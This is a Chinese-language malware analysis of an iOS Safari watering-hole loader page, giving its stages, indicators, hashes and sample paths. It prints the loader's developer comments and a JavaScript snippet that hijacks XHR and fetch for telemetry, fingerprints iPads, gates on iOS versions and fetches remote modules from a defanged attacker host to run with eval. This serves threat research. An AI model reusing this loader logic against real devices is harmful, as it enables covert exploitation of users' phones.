# [sample] iOS 2026-12 中文工程注释在野 iOS Safari 水坑加载框架（ios[.]qnios[.]cn 实样：2026-11-23 XHR 遥测监控与 iOS <18 版本门控加载 49554fde.js）

* **攻击类型**：移动端 WebKit 浏览器水坑载荷加载框架（无交互空白页面 + XHR/Fetch 原型链劫持网络活动遥测 + 页面级异常回传 + iPadOS 桌面模式指纹识别与 iOS 精准版本门控 JS 分发）
* **活跃时间与地区**：`2026-12-02` 捕获（页面源码保留多处简体中文研发迭代注释，标注日期涵盖 `2026-09-11`、`2026-09-23` 及 `2026-11-23`） · 面向全球 iOS 与 iPadOS Safari 终端及中文开发维护链条 · 单包实样体积 `8,580` 字节（未披露具体在野感染量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族与投递类型**：`iOS-WebKit-WateringHole-HTML`
  * **远端分发域名与路径**：`hxxps://ios[.]qnios[.]cn`（代码中命名为 `cfHost`，上方注释为 `// CloudFront Domain`；脚本子目录 `peFolder = 'pe'`）
  * **遥测与错误日志端点**：`/logs?id=-2`（XHR/Fetch 上传目标与字节体积监控）、`/logs?id=-1`（页面级 `onerror` / `unhandledrejection` 及模块加载失败 `modfail` 上报）
  * **门控加载的远端 JS 模块名**：
    * `iOS < 18` 分支：`49554fde7424c31c.js`
    * `iOS 18.5` 分支（6 模块）：`0cb19f768eb8cd92.js`、`b6370a63769ad85a8f09bb7e32ab9270.js`、`7f34836f959001e80007a450303a0623.js`、`d50ec17b9da23b6bf54f395209070ef1.js`、`c6b18407988e513453a4932fe379b07a.js`、`d7e1006d30c0d1acc2e8a7853860d055.js`
    * `iOS 18.6.0–18.6.2` 分支（6 模块）：`0cb19f768eb8cd92.js`、`8b53567b1cd17d6582a27d8ce4c212ff.js`、`78acca7caaac22abe5b6c506287bb371.js`、`d50ec17b9da23b6bf54f395209070ef1.js`、`c6b18407988e513453a4932fe379b07a.js`、`d7e1006d30c0d1acc2e8a7853860d055.js`
  * **样本哈希（SHA-256）**：`3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5`（`3524aee50b3db384.html`，`8,580` 字节，207 行纯文本 HTML/JS）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/iOS-WebKit-WateringHole-HTML_3524aee50b3d_3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/iOS-WebKit-WateringHole-HTML_3524aee50b3db384.html`（另存语料库路径：`corpus/samples/unpacked/3524aee50b3db384/3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：水坑入口进入与无可见界面伪装

* **行为序列与强迫交互**：
  1. 受害者的 iOS 或 iPadOS 设备通过外部引流页面或嵌入 `iframe` 访问加载页 `3524aee50b3db384.html`（关联域名 `hxxps://ios[.]qnios[.]cn`）。
  2. 页面 `<head>` 设置 `Cache-Control: no-cache, no-store, must-revalidate`、`Pragma: no-cache` 与 `Expires: 0` 禁用本地缓存，`<title>` 置空且 `<body>` 内无任何可见文本、按钮或表单输入框，不向用户展示社会工程学弹窗，全程以零交互方式在后台启动脚本执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（该样本为无可见 DOM 文本与交互提示的纯静默加载框架页面）。

#### 阶段 2：XHR / Fetch 原型劫持与页面级异常遥测布防

* **行为序列与强迫交互**：
  1. 页面加载首段 `<script>` 即挂载网络活动监控钩子（开发者保留的简体中文注释标注开发日期为 `2026-11-23`）：劫持 `XMLHttpRequest.prototype.open` 与 `XMLHttpRequest.prototype.send` 以及 `window.fetch`，记录后续采集器/VM 每一次非 `/logs` 请求的目标 URL 前 180 字符与请求体字节大小，通过 `fetch("/logs?id=-2&text=...", { keepalive: true, mode: "no-cors" })` 静默回传。
  2. 次段 `<script>` 初始化 `_pgLog(tag, text)`，监听全局 `error` 与 `unhandledrejection` 事件，将运行时报错截断至 300 字符后上报至 `/logs?id=-1`（注释注明与 `0cb19f` 模块的 `print` 共用日志通道）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：iPad 桌面模式指纹识别、精准版本门控与防重入看护

* **行为序列与强迫交互**：
  1. **iOS/iPadOS 系统版本解析（含 iPadOS 桌面模式补丁）**：脚本先通过正则匹配 `User-Agent` 中的 `iPhone OS` 或 `CPU OS` 版本号；当遇到 iPadOS 开启“请求桌面网站”模式伪装成 `Macintosh` UA 时，通过 `navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1` 识别真机 iPad 并提取 `Version/([0-9._]+)`（真机 Mac 触点数为 0，不会误命中）。
  2. **版本门控与单分支选择**：
     * 调用 `_verOK(v)` 严格校验版本：仅放行 `iOS 18.5` 与 `18.6.0–18.6.2`（注释指出 `18.0~18.4` 及 `18.7+` 的 RCE 利用率接近零，开链属于浪费）；
     * 若主版本号 `ios_version[0] < 18`，则直接调用 `loadScript('49554fde7424c31c.js')` 加载旧版分支脚本；
     * 与同源样本 `c72a3d45` 不同，本样本虽声明了 `is_facebook` 常量（检测 `FBAN`、`FBAV`、`Instagram`、`Line`），但在 `main()` 条件分支中并未实际使用 `!is_facebook` 拦截。
  3. **5 分钟双存储防重入锁与 60 秒无进展重载**：命中 `iOS 18.5` / `18.6.0–18.6.2` 时，先检查 `localStorage` 与 `sessionStorage` 中的 `__gooll_hold` 5 分钟防重入窗口；同时通过 `_retryWatch()` 劫持 `Window.prototype.postMessage` 监听 `{t: 'r'}` 或 `{t: 'pr'}` 进展信号，若 60 秒内无进展且页面处于前台（`!document.hidden`），则在每会话最多 2 次上限内自动 `location.reload()` 重试（记录键 `__gooll_r18`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：并行拉取多阶段 JS、动态 `eval` 执行与跨窗口通信

* **行为序列与强迫交互**：
  1. 脚本调用 `loadAllJSFiles(files)` 对 6 个十六进制命名 JS 模块发起并行 `fetch(cfHost + "/pe/" + fname)`，每个文件配备 `AbortController` 8 秒超时保护与最多 3 次指数退避重试（`500 * attempt` 毫秒）；若模块拉取失败，向 `/logs?id=-1` 上报 `modfail` 日志。
  2. 全部模块存入 `window.modules` 后，向父级和顶层窗口发送 `window.parent.postMessage({t: 'o'}, '*')` 与 `window.top.postMessage({t: 'o'}, '*')` 通知启动状态，随即通过 `eval(window.modules['0cb19f768eb8cd92.js'])` 在页面上下文执行核心加载模块。
  3. **静态实证边界说明**：本样本为纯明文加载器入口 HTML，所引用的远端二阶段脚本 `49554fde7424c31c.js`、`0cb19f768eb8cd92.js` 及其余 5 个并行模块均托管于远端，未随当前静态 HTML 一并落盘，故后续内存/漏洞利用阶段未在本包字节中体现。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **研发期简体中文工程注释实证（原样保留于在野样本内）**：
   * `// 【2026-11-23】VM/XHR 网络活动监控：记录采集器/VM 的每一次上传目标与体积 → /logs?id=-2`
   * `// 【2026-09-23·④】页面级错误上报（onerror / unhandledrejection → /logs，与 0cb19f 的 print 同通道）`
   * `// 【2026-09-11 iPad 支持】原仅解析 "iPhone OS"：iPad 移动 UA（"iPad; CPU OS 15_1"）与 iPadOS 桌面模式（"Macintosh … Version/15.1"）都会解析失败 → ios_version=undefined → main() 空转 → 整条链一次都不启动（实测 223.102.103.246 iPad 15.1 反复访问零后续请求）。`
   * `// 【2026-09-23·①】版本门：只对受控版本开链（实测 18.0~18.4 / 18.7+ 的 RCE 率≈0，开链纯属浪费）`
   * `// 【2026-09-23·⑤】单次加载 8s 超时保护：防 fetch 挂起（非失败）拖死整链`
   * `// 【2026-09-23·⑥】成功后防重入锁（5 分钟，ls+ss 双写）：链产生进展即写锁、5 分钟内不再执行；无进展不写锁（保 ③ 重试）`
   * `// 【2026-09-23·③】页面级重试看护：仅当"链无任何进展"时自动重载（最多 2 次/会话）；有进展即停手并写 ⑥ 锁`
2. **XHR / Fetch 原型监控与核心版本门控代码片段（已对域名做安全脱敏）**：
   ```javascript
   // XHR & Fetch 原型劫持遥测（上报至 /logs?id=-2）
   var _X = XMLHttpRequest.prototype.open, _S = XMLHttpRequest.prototype.send;
   XMLHttpRequest.prototype.open = function (m, u) {
       try { this.__mon = String(u); } catch (e) {}
       return _X.apply(this, arguments);
   };
   XMLHttpRequest.prototype.send = function (b) {
       try {
           if (this.__mon && this.__mon.indexOf("/logs") === -1)
               _rep("xhr|" + String(this.__mon).slice(0, 180) + "|" + (b ? (b.byteLength || b.length || 0) : 0));
       } catch (e) {}
       return _S.apply(this, arguments);
   };

   // 桌面模式 iPad 识别与版本分支加载（cfHost = 'hxxps://ios[.]qnios[.]cn'）
   if (!version && navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1) {
       version = /Version\/([0-9._]+)/g.exec(ua)?.[1];
   }
   if (ios_version && ios_version[0] === 18 && _verOK(ios_version)) {
       // 并行拉取 6 个十六进制 JS 模块并执行 eval(window.modules['0cb19f768eb8cd92.js'])
       window.top.postMessage({t: 'o'}, '*');
       eval(window.modules['0cb19f768eb8cd92.js']);
   } else if (ios_version && typeof ios_version[0] === "number" && ios_version[0] < 18) {
       loadScript('49554fde7424c31c.js');
   }
   ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无独立外部网页报告（本档案依据本地捕获实样静态逆向与主事件档案 [2026 在野 iOS 18.5–18.6.2 WebKit 水坑多阶段 JS 载荷链与 iPad 桌面模式指纹门控事件](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/wiki/[APT攻击]%20APT%20Campaigns/[APT]%202026在野iOS18.5-18.6.2%20WebKit水坑多阶段JS载荷链与iPad桌面模式指纹门控案.md) 整理）。
* **真实下载样本**（来源池：MalwareBazaar）：
  * `iOS-WebKit-WateringHole-HTML`（`3524aee50b3db384.html`）| SHA-256：[`3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5`](https://bazaar.abuse.ch/sample/3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5/) | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/raw_archives/iOS-WebKit-WateringHole-HTML_3524aee50b3d_3524aee50b3db3843f7e6296b93c7bf852cf7e542c269c57e9339a98ed5740e5.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/iOS/malicious_samples/payloads/iOS-WebKit-WateringHole-HTML_3524aee50b3db384.html`
